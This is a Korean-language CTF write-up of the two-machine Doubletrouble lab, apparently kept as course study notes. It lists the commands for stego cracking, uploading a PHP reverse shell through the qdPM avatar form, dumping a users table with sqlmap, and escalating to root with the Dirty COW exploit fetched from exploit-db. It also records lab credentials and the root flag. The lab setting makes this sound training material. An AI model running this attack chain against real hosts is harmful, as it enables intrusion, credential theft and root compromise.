# 5주차 - CTF: Doubletrouble (머신 2개: qdPM → OVA → Dirty COW)

> "Double Trouble" = 머신이 둘. 첫 머신에서 두 번째 VM(.ova)을 얻어 그 안을 다시 공략.
> 머신 A: 192.168.56.112 (qdPM 웹앱) / 머신 B: 192.168.56.113 (A에서 받은 OVA를 띄운 것)
> 공격자 칼리: 192.168.56.71 (host-only)

---

## 1. 명령어 정리

### 정찰 (두 머신 공통)

| 명령어 | 기능 |
|---|---|
| `sudo nmap -sn 192.168.56.0/24` | 호스트 발견 |
| `sudo nmap -A -p- 192.168.56.112` | 전체 포트 + 서비스/OS 상세 |
| `sudo dirb http://192.168.56.112` | 디렉터리 탐색 |
| `sudo gobuster dir -u http://192.168.56.112 -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt` | 디렉터리 브루트포스 (소문자 워드리스트) |
| `sudo nikto --host http://192.168.56.113` | 웹 취약점 자동 스캐너 |

### 스테가노그래피 (머신 A)

| 명령어 | 기능 |
|---|---|
| `wget http://192.168.56.112/secret/doubletrouble.jpg` | 숨은 이미지 다운로드 |
| `sudo apt install -y stegseek` | steghide 크래커 설치 |
| `stegseek doubletrouble.jpg /usr/share/wordlists/rockyou.txt -xf img` | 이미지 속 숨긴 데이터를 사전으로 크랙·추출 |
| `cat img` | 추출된 자격증명 확인 |

### 웹 공격 (머신 A - qdPM)

| 명령어 | 기능 |
|---|---|
| `head -50 /usr/share/webshells/php/php-reverse-shell.php` | 리버스 셸 소스 확인(IP/포트 수정용) |
| `nc -lvnp 1234` | 리스너 대기 |

### SQL 인젝션 (머신 B - sqlmap)

| 명령어 | 기능 |
|---|---|
| `sqlmap -u http://192.168.56.113/index.php` | URL만 테스트 (→ 파라미터 못 찾음) |
| `sqlmap -u http://192.168.56.113/index.php --forms` | 페이지의 폼을 자동 탐지해 테스트 |
| `sqlmap ... --forms --dbs` | 데이터베이스 목록 추출 |
| `sqlmap ... --forms -D doubletrouble --tables` | 테이블 목록 추출 |
| `sqlmap ... --forms -D doubletrouble -T users --columns` | 컬럼 목록 추출 |
| `sqlmap ... --forms -D doubletrouble -T users --dump` | users 테이블 내용 덤프 |

### 권한 상승 (머신 B - Dirty COW)

| 명령어 | 기능 |
|---|---|
| `wget https://www.exploit-db.com/exploits/40839` | Dirty COW 익스플로잇 다운로드 |
| `sudo python -m http.server` | 피해자에게 익스플로잇 전달용 웹서버 |
| `mv 40839.c dirty.c` | 파일명 정리 |
| `gcc -pthread dirty.c -o dirty -lcrypt` | 컴파일 (스레드·crypt 라이브러리 링크) |
| `./dirty` | 실행 → root 계정(firefart) 생성 |
| `su firefart` | root 전환 |

---

## 2. 어려운 부분

### (1) stegseek 옵션 - 워드리스트는 `-w`가 아님
- **왜 막혔나**: `stegseek doubletrouble.jpg -w rockyou.txt -xf img` 로 쳤더니 `unknown argument "-w"` 에러.
- **어떻게 풀었나**: stegseek은 워드리스트를 **위치 인자**로 받는다. `-w` 없이 `stegseek [이미지] [워드리스트]` 로 고치니 됨.
- **결과**: passphrase `92camaro`, 원본 파일명 `creds.txt`, 추출 파일 `img` → 내용 `otisrush@localhost.com / otis666`.

### (2) sqlmap "no parameter found" - `--forms`
- **왜 막혔나**: `sqlmap -u .../index.php` 만 주니 `CRITICAL: no parameter(s) found`. 로그인 폼은 URL에 테스트할 파라미터가 없어서.
- **어떻게 풀었나**: `--forms` 를 붙여 sqlmap이 **페이지의 폼을 자동으로 긁어** 입력칸(uname/psw)을 파라미터로 테스트하게 함. (에러 메시지가 `rerun with '--forms'` 로 직접 알려줌)
- **원리**: `-u`만 주면 GET 파라미터(`?id=1`)를 찾는데, 로그인은 POST 폼이라 없다. `--forms`가 폼의 입력 필드를 파라미터로 잡아준다. (판서의 `user=test & pass=1234` 가 이 파라미터)

### (3) qdPM 아바타 업로드로 RCE
- **왜 막혔나**: qdPM에 로그인은 됐는데 셸 딸 통로가 안 보임.
- **어떻게 풀었나**: **myAccount(프로필) 아바타 업로드**에 이미지 대신 `rshell.php`(PHP 리버스 셸)를 올림 → `/uploads/users/601477-rshell.php` 로 접근해 실행 → 셸 획득.
- **단서**: myAccount에서 `imagecreatetruecolor()` 관련 **Fatal error**가 떴는데, 이게 "여기서 이미지(파일) 업로드를 처리한다"는 힌트였다. 이미지 검증이 허술해 php가 그대로 올라감.

### (4) `doubletrouble.ova` 발견 = 두 번째 머신
- **왜 헷갈렸나**: 머신 A를 어느 정도 뚫었는데 뭔가 더 있는 느낌.
- **어떻게 풀었나**: `/uploads/` 디렉터리 목록(Index of /uploads)에 **`doubletrouble.ova`(394M)** 가 있었다. 이건 **통째 가상머신 파일**. 다운로드해서 VMware/VirtualBox로 import → 그게 머신 B(192.168.56.113). "Double Trouble"의 정체.
- **원리**: OVA는 VM을 통째로 담은 배포 파일. 이걸 내려받아 띄우면 **두 번째 타깃**이 생긴다.

### (5) Dirty COW 컴파일·실행
- **왜 막혔나**: clapton(uid 1000)으로 들어왔지만 일반 사용자. sudo도 마땅치 않음.
- **어떻게 풀었나**: 커널이 오래됨(Dirty COW 취약) → exploit-db 40839 다운로드 → 피해자에 전달 → `gcc -pthread dirty.c -o dirty -lcrypt` 컴파일 → `./dirty` 실행 → root 계정 `firefart` 생성 → `su firefart` → root.
- **컴파일 옵션 의미**: `-pthread`(스레드 사용 - 경쟁 상태를 노리므로 필수), `-lcrypt`(암호화 라이브러리 링크 - /etc/passwd 비번 해시 생성에 필요).

---

## 3. 내용 정리

### 전체 공격 흐름

**[머신 A] 192.168.56.112 - qdPM**
1. 정찰: nmap → gobuster/dirb → `/secret/doubletrouble.jpg` 발견.
2. 스테가노그래피: `stegseek`으로 jpg 속 숨긴 데이터 크랙 → `otisrush@localhost.com / otis666` 입수.
3. qdPM 로그인: 그 계정으로 qdPM 관리자 로그인. (`/core/config/database...` 에서 DB 설정 `otis` 계정도 노출됨)
4. RCE: myAccount 아바타 업로드로 `rshell.php` 올림 → 리버스 셸 획득.
5. 발견: `/uploads/`에 `doubletrouble.ova`(394M) → 다운로드 → 머신 B로.

**[머신 B] 192.168.56.113 - OVA를 띄운 VM**
6. 정찰: nmap, gobuster, dirb, nikto → `index.php`(Double Trouble Administration Login) 로그인 폼 발견.
7. SQL 인젝션: `sqlmap --forms` 로 폼 파라미터 공략 → `--dbs` → `-D doubletrouble --tables` → `-T users --dump` →
   - `montreux / GfsZxc1`
   - `clapton / ZubZub99`
8. SSH 접속: `ssh clapton@192.168.56.113` (ZubZub99).
9. 권한 상승: Dirty COW(40839) 컴파일·실행 → `firefart`(root) → `/root/root.txt` = `1B8EEA89EA92CECB931E3CC25AA8DE21`.

### 핵심 개념

**스테가노그래피 & stegseek**
- 스테가노그래피 = 이미지·오디오 등 **파일 안에 데이터를 숨기는** 기법.
- `steghide`로 암호 걸어 숨긴 걸 `stegseek`이 **사전으로 빠르게 크랙**해서 추출. 옵션 없이 `stegseek [파일] [워드리스트]` 형식.
- zip/ssh 키 크랙과 같은 "사전 공격" 계열. 대상이 이미지 속 은닉 데이터일 뿐.

**파라미터 (판서 내용)**
- 파라미터 = 요청에 실어 보내는 **"이름=값" 한 쌍**. 로그인 폼에 입력한 값이 `username=test`, `password=1234` 처럼 묶여 서버로 간다. 판서의 `user=test & pass=1234` 가 이것(`&`는 파라미터 구분자).
- 서버는 이 값을 **DB에 조회**한다(판서의 → DB 화살표). "username이 test이고 password가 1234인 사람 있나?"
- 사용자가 값을 **마음대로 바꿔 보낼 수 있어서**, 이 값이 DB 쿼리에 그대로 들어가면 **SQL 인젝션**이 된다.
- **GET**: URL에 붙음(`?user=test`). **POST**: 본문에 실림(로그인은 보통 POST). → sqlmap이 `-u`만으로 못 찾고 `--forms`가 필요했던 이유.

**sqlmap 자동 SQL 인젝션**
- 파라미터 값에 SQL 구문을 끼워넣어 DB 반응을 보는 자동 도구.
- 흐름: 주입 가능 파라미터 탐지 → `--dbs`(DB 목록) → `--tables`(테이블) → `--columns`(컬럼) → `--dump`(내용 추출). 점점 깊이 파고드는 구조.

**파일 업로드 RCE**
- 이미지 업로드에 검증이 허술하면 php 같은 **실행 파일을 올려** 웹서버가 실행하게 만들 수 있다. qdPM 아바타가 그 통로였다.

**OVA**
- 가상머신을 통째로 담은 배포 파일. 받아서 import하면 그대로 돌아간다. 이 CTF의 "두 번째 트러블".

**Dirty COW (CVE-2016-5195)**
- COW(Copy-On-Write) = 커널이 메모리를 복사할 때 쓰는 기법. 여기 **경쟁 상태(race condition)** 버그가 있어, 일반 사용자가 **읽기 전용 파일에 쓰기**가 가능해진다.
- 이를 이용해 `/etc/passwd`(root만 쓸 수 있는 파일)에 **root 계정(firefart)을 몰래 추가** → root 권한 획득.
- Linux Kernel 2.6.22 - 3.9 영향. 오래된 커널에서만 통하므로 `uname -r`로 버전 확인이 선행.
- 40839 버전 = `/etc/passwd` 방식, 작성자 FIREFART (그래서 생성되는 계정명이 firefart).

### 참고 - 흩어진 자격증명
- stego의 `img` → `otis666` (qdPM 로그인에 사용)
- 웹 `database.yml` → `otis` / `rush` (urlencode php로 표시됨)
- sqlmap 덤프 → `montreux/GfsZxc1`, `clapton/ZubZub99` (SSH에 사용)
- 여러 자격증명이 흩어져 있어, **어느 걸 어디에 쓰는지** 구분하는 게 이 머신의 특징.
